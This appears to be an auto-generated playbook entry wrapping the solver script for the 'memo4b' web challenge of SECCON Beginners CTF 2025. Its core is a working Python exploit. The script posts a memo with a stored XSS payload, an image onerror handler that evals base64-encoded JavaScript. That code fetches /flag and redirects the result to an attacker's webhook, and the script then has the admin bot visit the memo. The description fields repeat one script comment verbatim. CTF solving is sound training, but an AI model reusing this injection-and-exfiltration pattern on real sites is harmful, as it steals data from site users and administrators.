# solver

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F5199952DB3C3FE4`
> Repository: SECCON/SECCON_Beginners_CTF_2025
> Original path: web/memo4b/solver/solver.py
> Source: https://github.com/SECCON/SECCON_Beginners_CTF_2025/blob/4634eb65935a085def1c88abab2c67752d5fe822/web/memo4b/solver/solver.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** SECCON Beginners CTF 2025
**Difficulty:** 

## Description

!/usr/bin/env python3 1. メモを投稿 2. botに訪問を依頼 3. Webhookでフラグを確認

## Concept

!/usr/bin/env python3 1. メモを投稿 2. botに訪問を依頼 3. Webhookでフラグを確認

## Objective

Use the documented solver script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solver
- web_exploitation
- Python

## Tools

python

## Phases

### analysis: Review the documented script

!/usr/bin/env python3 1. メモを投稿 2. botに訪問を依頼 3. Webhookでフラグを確認

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solver

Run the documented solver script with challenge-specific values.

```python
#!/usr/bin/env python3
import requests
import base64

WEBHOOK_URL = "https://**REDACTED**"  # TODO: 攻撃者のサーバーを指定してください
WEB_URL = "http://memo4b.challenges.beginners.seccon.jp:50000"
BOT_URL = "http://memo4b.challenges.beginners.seccon.jp:50001"

js_code = f"fetch('/flag').then(r=>r.text()).then(f=>location='{WEBHOOK_URL}?flag='+f)"
encoded = base64.b64encode(js_code.encode()).decode()
payload = f':https://example.com/x.jpg#" onerror="eval(atob(\'{encoded}\'))":'

data = {
    "title": "Test",
    "md": payload
}

# 1. メモを投稿
r = requests.post(WEB_URL + "/", data=data, allow_redirects=False)
post_id = r.headers["Location"].split("/")[-1]
print(f"[+] Created post: {post_id}")

# 2. botに訪問を依頼
r = requests.post(BOT_URL + "/visit", json={"postId": post_id})
print(f"[+] Bot visit status: {r.text}")

# 3. Webhookでフラグを確認
print(f"[+] Check your webhook at: {WEBHOOK_URL}")
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `SECCON/SECCON_Beginners_CTF_2025`
- Path: `web/memo4b/solver/solver.py`
- Commit: `4634eb65935a085def1c88abab2c67752d5fe822`
- URL: https://github.com/SECCON/SECCON_Beginners_CTF_2025/blob/4634eb65935a085def1c88abab2c67752d5fe822/web/memo4b/solver/solver.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
